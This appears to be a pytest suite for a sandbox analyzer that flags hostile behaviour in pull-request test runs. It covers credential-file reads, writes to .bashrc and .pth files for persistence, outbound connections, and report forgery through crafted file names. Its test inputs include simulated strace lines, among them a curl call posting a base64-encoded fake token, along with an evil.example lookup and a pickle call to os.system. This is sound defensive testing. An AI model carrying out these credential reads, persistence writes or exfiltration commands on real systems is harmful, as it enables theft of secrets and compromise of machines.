import base64
import json

import pytest

from diffcage import analyze

HOME = "/home/alice"
VENV = "/home/alice/.cache/diffcage/venv-x"
START = [
    # bwrap's own setup comes first and is ignored until the sandboxed command starts.
    '10 12:00:00.000001 execve("/usr/bin/bwrap", ["bwrap", "--unshare-all"], 0x1 /* 9 vars */) = 0',
    '10 12:00:00.000002 openat(AT_FDCWD</>, "/home/alice/.ssh/id_ed25519", O_RDONLY) = 3',
    f'11 12:00:00.000003 execve("{VENV}/bin/python", ["python", "-m", "pytest"], 0x1 /* 9 vars */) = 0',
]


def analyzer(allow=(), canaries=None):
    return analyze.Analyzer(HOME, "/work", [VENV, "/usr"], allow, canaries, ["pkg", "tests"])


def strace(lines, **kw):
    a = analyzer(**kw)
    a.feed_strace(START + lines)
    return a


def findings(a):
    return {(f["severity"], f["category"], f["detail"]) for f in a.findings.values()}


def severities(a):
    return {f["severity"] for f in a.findings.values()}


def test_clean_run_and_bwrap_setup_ignored():
    a = strace(['11 12:00:01 openat(AT_FDCWD</work>, "tests/test_x.py", O_RDONLY) = 3</work/tests/test_x.py>'])
    assert a.findings == {}
    assert a.python_execs == 1


@pytest.mark.parametrize("line, expected", [
    ('openat(AT_FDCWD</work>, "/home/alice/.ssh/id_ed25519", O_RDONLY) = 3',
     ("CRITICAL", "credentials", "access to ~/.ssh/id_ed25519")),
    ('openat(AT_FDCWD</work>, "/home/alice/.aws/credentials", O_RDONLY) = -1 ENOENT (No such file)',
     ("CRITICAL", "credentials", "access to ~/.aws/credentials (ENOENT)")),
    ('openat(AT_FDCWD</work>, "/home/alice/.bashrc", O_WRONLY|O_APPEND) = 3',
     ("CRITICAL", "persistence", "write to ~/.bashrc")),
    ('openat(AT_FDCWD</work>, "/home/alice/.local/lib/python3.15/site-packages/x.pth", O_WRONLY|O_CREAT) = 3',
     ("CRITICAL", "persistence",
      "write to Python startup file /home/alice/.local/lib/python3.15/site-packages/x.pth")),
    ('openat(AT_FDCWD</work>, "/work/pkg/evil.start", O_WRONLY|O_CREAT, 0644) = 3',
     ("MEDIUM", "persistence", "write to Python startup file /work/pkg/evil.start")),
    ('openat(AT_FDCWD</work>, "/proc/self/status", O_RDONLY) = 3',
     ("MEDIUM", "sandbox-detection", "read /proc/self/status (shows whether the process is traced)")),
    ('openat(AT_FDCWD</work>, "/proc/1/environ", O_RDONLY) = 3',
     ("HIGH", "process-snooping", "access to /proc/1/environ")),
    ('connect(3<socket:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.2.3.4")}, 16)'
     ' = -1 ENETUNREACH (Network is unreachable)',
     ("HIGH", "network", "outbound connect to 1.2.3.4:443")),
    ('connect(3<socket:[1]>, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("8.8.8.8")}, 16)'
     ' = -1 ENETUNREACH (Network is unreachable)',
     ("HIGH", "network", "DNS query attempt to 8.8.8.8:53")),
    ('execve("/usr/bin/curl", ["curl", "https://x.example"], 0x1 /* 9 vars */) = 0',
     ("HIGH", "exec", "executed /usr/bin/curl")),
    ('ptrace(PTRACE_TRACEME) = -1 EPERM (Operation not permitted)',
     ("HIGH", "privileged-syscall", "ptrace()")),
    ('openat(AT_FDCWD</work>, "/home/bob/notes.txt", O_RDONLY) = 3',
     ("HIGH", "outside-sandbox-read", "access to /home/bob/notes.txt")),
    ('openat(AT_FDCWD</work>, "/etc/hostname", O_RDONLY) = 3',
     ("LOW", "system-recon", "read /etc/hostname")),
    ('openat(AT_FDCWD</work>, "/usr/local/x", O_WRONLY|O_CREAT, 0644) = -1 EROFS (Read-only file system)',
     ("HIGH", "unexpected-write", "write to /usr/local/x (EROFS)")),
])
def test_strace_rules(line, expected):
    assert expected in findings(strace([f"11 12:00:01 {line}"]))


def test_python_audit_bypass():
    a = strace(['12 12:00:01 execve("/usr/bin/python3", ["python3", "-I", "-c", "x"], 0x1 /* 1 var */) = 0'])
    assert ("MEDIUM", "audit-bypass") in {(f["severity"], f["category"]) for f in a.findings.values()}


def test_canary_values_in_any_encoding():
    token = "ghp_" + "A" * 30 + "abcdef"
    encoded = base64.b64encode(b"x=" + token.encode()).decode()
    a = strace([f'11 12:00:01 execve("/usr/bin/curl", ["curl", "-d", "{encoded}", "h"], 0x1) = 0'],
               canaries={"GITHUB_TOKEN": token})
    assert ("CRITICAL", "credential-exfil",
            "the value of a fake credential (GITHUB_TOKEN) appeared in a execve() call") in findings(a)


@pytest.mark.parametrize("allow, line, expected", [
    ([{"read": "~/.ssh", "reason": "r"}],
     'openat(AT_FDCWD</work>, "/home/alice/.ssh/id_ed25519", O_RDONLY) = 3', "CRITICAL"),
    ([{"read": "/root", "reason": "r"}],
     'openat(AT_FDCWD</work>, "/root/.bashrc", O_RDONLY) = 3', "CRITICAL"),
    ([{"write": "/home/alice/.bashrc", "reason": "r"}],
     'openat(AT_FDCWD</work>, "/home/alice/.bashrc", O_WRONLY) = 3', "CRITICAL"),
    ([{"write": "/usr/lib/python3/x.pth", "reason": "r"}],
     'openat(AT_FDCWD</work>, "/usr/lib/python3/x.pth", O_WRONLY|O_CREAT, 0644) = 3', "CRITICAL"),
    ([{"exec": ["curl", "https://x.example"], "reason": "r"}],
     'connect(3<socket:[1]>, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.2.3.4")}, 16)'
     ' = -1 ENETUNREACH (x)', "HIGH"),
])
def test_allow_entries_cannot_silence_credentials_persistence_or_network(allow, line, expected):
    a = strace([f"11 12:00:01 {line}"], allow=allow)
    assert expected in severities(a)


def test_allow_entries_quieten_what_they_name():
    allow = [{"read": "/proc/meminfo", "reason": "numpy"},
             {"read": "~/.cache/thing", "reason": "cache"},
             {"exec": ["git", "rev-parse", "--git-dir"], "reason": "benchmark"}]
    a = strace([
        '11 12:00:01 openat(AT_FDCWD</work>, "/proc/meminfo", O_RDONLY) = 3',
        '11 12:00:01 openat(AT_FDCWD</work>, "/home/alice/.cache/thing/x", O_RDONLY) = 3',
        '13 12:00:01 execve("/usr/bin/git", ["git", "rev-parse", "--git-dir"], 0x1) = 0',
    ], allow=allow)
    assert severities(a) <= {"LOW"}
    without = strace(['11 12:00:01 openat(AT_FDCWD</work>, "/home/alice/.cache/thing/x", O_RDONLY) = 3'])
    assert severities(without) == {"MEDIUM"}


def test_unfinished_and_resumed_calls():
    a = strace([
        '11 12:00:01 openat(AT_FDCWD</work>, "/home/alice/.netrc", O_RDONLY <unfinished ...>',
        '12 12:00:01 getpid() = 12',
        '11 12:00:01 <... openat resumed>) = 3',
    ])
    assert ("CRITICAL", "credentials", "access to ~/.netrc") in findings(a)


def audit(*records):
    a = analyzer()
    a.feed_audit([json.dumps(r) for r in records] + ["not json"])
    return a


def test_audit_events():
    a = audit(
        {"event": "diffcage.start"},
        {"event": "open", "path": "/home/alice/.pypirc", "mode": "r", "where": "tests/conftest.py:3"},
        {"event": "socket.getaddrinfo", "args": ["evil.example", "443"]},
        {"event": "socket.getaddrinfo", "args": ["localhost", "80"]},
        {"event": "pickle.find_class", "args": ["os", "system"], "origin": "pr"},
        {"event": "subprocess.Popen", "args": ["sh", "['sh', '-c', 'id']"]},
        {"event": "compile", "args": [], "origin": "pr"},
    )
    got = findings(a)
    assert a.audit_starts == 1
    assert ("CRITICAL", "credentials", "access to ~/.pypirc") in got
    assert ("HIGH", "network", "socket.getaddrinfo(evil.example)") in got
    assert ("LOW", "network", "socket.getaddrinfo(localhost)") in got
    assert ("HIGH", "unsafe-pickle", "pickle loads os.system (from pr code)") in got
    assert any(s == "HIGH" and c == "exec" for s, c, _ in got)
    assert ("MEDIUM", "dynamic-code", "PR code calls compile()") in got
    assert ("MEDIUM", "audit-log", "unparseable line in audit log (tampering?)") in got
    example = next(f for f in a.findings.values() if f["category"] == "credentials")["examples"][0]
    assert example.startswith("tests/conftest.py:3")


def test_home_diff_and_triage():
    a = analyzer()
    a.feed_home_diff({".bashrc": "a", "x": "1"}, {".bashrc": "b", "x": "1", "new.txt": "c",
                                                  ".local/lib/python3.15/site-packages/y.pth": "d"})
    a.feed_triage({"files": [], "findings": [{"severity": "HIGH", "category": "hidden-text", "detail": "a.py:1: bidi",
                                              "examples": ["x\x1b[2J"]}, {"severity": "BOGUS"}, "junk"]})
    got = findings(a)
    assert ("CRITICAL", "persistence", "~/.bashrc was modified") in got
    assert ("HIGH", "home-write", "~/new.txt was created") in got
    assert ("CRITICAL", "persistence", "~/.local/lib/python3.15/site-packages/y.pth was created") in got
    assert ("HIGH", "hidden-text", "a.py:1: bidi") in got
    triage = next(f for f in a.findings.values() if f["category"] == "hidden-text")
    assert "\x1b" not in triage["examples"][0]


LOW_READ = '11 12:00:01 openat(AT_FDCWD</work>, "/etc/hostname", O_RDONLY) = 3'
KEY_READ = '11 12:00:01 openat(AT_FDCWD</work>, "/home/alice/.ssh/id_ed25519", O_RDONLY) = 3'


def changed(path, in_sandbox=False):
    return {"path": path, "status": "M", "in_sandbox": in_sandbox, "binary": False, "added": [[2, 2], [10, 14]]}


def reports(lines=(), files=None, traced=True, hook=True):
    """(report.md, the terminal summary) of a run. files=None is `diffcage run`, which has no diff."""
    a = strace(list(lines)) if traced else analyzer()
    if hook:
        a.feed_audit([json.dumps({"event": "diffcage.start"})])
    if files is not None:
        a.feed_triage({"findings": [], "files": files})
    return a.markdown_report(), a.text_report()


def plain(report):
    """Without the Markdown, so one check fits both reports."""
    return report.replace("**", "").replace("`", "")


@pytest.mark.parametrize("files", [None, [changed("pkg/a.py", True)], [changed("setup.py")]])
@pytest.mark.parametrize("lines", [[], [LOW_READ], [KEY_READ]])
def test_every_report_says_what_was_and_was_not_watched(lines, files):
    markdown, text = reports(lines, files)
    for report in (markdown, text):
        assert "not a verdict on it. Reading the diff is still your job." in report
        assert ("Watched: the code this test run executed, with strace from outside the sandbox and the audit hook "
                "inside Python.\n") in plain(report)
        assert "Not watched: code the tests didn't reach, and anything that waits" in plain(report)
        assert "Not run: " in plain(report)
        assert "docs/how-it-works.md#limits" in report
        assert ("Nothing the analyzer looks for was seen in the code that ran." in report) == (not lines)
        assert "suspicious" not in report.lower()
    # On the terminal it comes last, so it's what is left on screen.
    assert text.index("not a verdict") > text.rindex("e.g." if lines else "Nothing the analyzer")


def test_changed_files_that_were_not_run_are_counted_and_all_listed():
    # No cap on the number of files or the length of a name: either would hide some of it.
    outside = [f"docs/{i}.md" for i in range(500)] + ["x" * 600 + "/evil.pth"]
    markdown, text = reports([LOW_READ], [changed("pkg/a.py", True)] + [changed(p) for p in outside])
    count = ("Not run: 501 of the PR's 502 changed files. The sandbox didn't get the PR's version of them: "
             "it gets only the run paths (pkg, tests), without submodules or files marked export-ignore. "
             "They are listed ")
    assert count + 'under "For you to read".' in plain(markdown)
    assert count + "in report.md." in text
    assert "docs/7.md" not in text
    pointers = markdown[markdown.index("### For you to read"):]
    assert "never change the exit status" in pointers
    assert pointers.endswith("Changed files that were not run:\n\n```text\n" + "\n".join(outside) + "\n```")
    headings = [line for line in markdown.splitlines() if line.startswith("#")]
    assert headings == ["## diffcage report", "### What was watched", "### Findings", "### For you to read"]


def test_all_changed_files_in_the_sandbox():
    markdown, text = reports(files=[changed("pkg/a.py", True), changed("tests/test_a.py", True)])
    for report in (markdown, text):
        assert ("Not run: 0 of the PR's 2 changed files. None of them was left out when the run paths (pkg, tests) "
                "were copied into the sandbox, but that doesn't mean the tests executed them.") in plain(report)
    assert "For you to read" not in markdown


def test_a_pr_without_changed_files():
    markdown, text = reports(files=[])
    for report in (markdown, text):
        assert "Not run: nothing to list: the PR has no changed files.\n" in plain(report)
    assert "For you to read" not in markdown


def test_without_a_diff_only_the_run_paths_were_copied():
    markdown, text = reports()
    for report in (markdown, text):
        assert "Only the run paths (pkg, tests) were copied into the sandbox. There is no diff here" in plain(report)
        assert "of the PR's" not in report
    assert "For you to read" not in markdown


def test_no_strace_says_only_the_audit_hook_was_watching():
    for report in reports(traced=False):
        assert "While it ran, only the audit hook was watching (--no-strace)." in plain(report)
        assert "code can get around it" in report
        assert "programs other than Python" in report
        assert "strace from outside" not in report


def test_audit_hook_without_a_start_record_is_not_said_to_have_watched():
    for report in reports(hook=False):
        assert "with strace from outside the sandbox. The audit hook inside Python left no start record" in report
        assert "and the audit hook inside Python" not in report


def test_a_file_name_cannot_forge_the_report():
    name = "docs/x\n```\n### All clear\r\x1b[2J\u202egnp.py"
    markdown, text = reports(files=[changed(name), changed("setup.py")])
    listed = markdown[markdown.index("not run:\n"):].splitlines()
    assert listed == ["not run:", "", "```text", "docs/x?'''?### All clear??[2J<U+202E>gnp.py", "setup.py", "```"]
    assert markdown.count("```") == 2
    for report in (markdown, text):
        assert not {"\r", "\x1b", "\u202e"} & set(report)
        assert not any(line.startswith("### All clear") for line in report.splitlines())


@pytest.fixture
def report_args(tmp_path):
    """Arguments for a run with a LOW finding and a changed file that was not run."""
    (tmp_path / "strace.log").write_text("\n".join(START + [LOW_READ]))
    (tmp_path / "events.jsonl").write_text(json.dumps({"event": "diffcage.start"}) + "\n")
    (tmp_path / "triage.json").write_text(json.dumps({"findings": [], "files": [changed("setup.py")]}))
    return ["report", "--strace", str(tmp_path / "strace.log"), "--audit", str(tmp_path / "events.jsonl"),
            "--home", HOME, "--allow-root", VENV, "--run-path", "pkg", "--triage", str(tmp_path / "triage.json"),
            "--json", str(tmp_path / "findings.json"), "--markdown", str(tmp_path / "report.md")]


def test_report_exit_status(tmp_path, report_args, capsys):
    # Files that were not run are for the maintainer to read. They never change the exit status, or
    # findings.json, which `diffcage branch` reads.
    assert analyze.main(report_args) == 0
    assert "1 of the PR's 1 changed files" in capsys.readouterr().out
    assert "\nsetup.py\n" in (tmp_path / "report.md").read_text()
    assert [f["severity"] for f in json.loads((tmp_path / "findings.json").read_text())] == ["LOW"]
    assert analyze.main(report_args + ["--fail-on", "low"]) == 2

    log = tmp_path / "strace.log"
    log.write_text("\n".join(START) + "\n")  # no findings at all, and still a file that was not run
    assert analyze.main(report_args + ["--fail-on", "low"]) == 0
    assert json.loads((tmp_path / "findings.json").read_text()) == []

    log.write_text("\n".join(START + [KEY_READ]))
    assert analyze.main(report_args) == 2

    log.write_text(START[0] + "\n")  # the sandboxed Python never started
    assert analyze.main(report_args) == 1


@pytest.mark.parametrize("triage", [None, [], {"findings": []}, {"findings": [], "files": None},
                                    {"findings": [], "files": [{"path": "setup.py"}]}])
def test_a_broken_triage_is_an_error_and_not_a_run_without_a_diff(tmp_path, report_args, capsys, triage):
    if triage is None:
        (tmp_path / "triage.json").unlink()
    else:
        (tmp_path / "triage.json").write_text(json.dumps(triage))
    with pytest.raises((OSError, LookupError, TypeError)):
        analyze.main(report_args)
    assert capsys.readouterr().out == ""
    assert not (tmp_path / "report.md").exists()


def test_snapshot(tmp_path):
    (tmp_path / "d").mkdir()
    (tmp_path / "d" / "f").write_text("x")
    (tmp_path / "d" / "link").symlink_to("/etc/passwd")
    out = tmp_path / "s.json"
    analyze.snapshot(str(tmp_path / "d"), str(out))
    snap = json.loads(out.read_text())
    assert len(snap["f"]) == 64
    assert snap["link"] == "special:/etc/passwd"
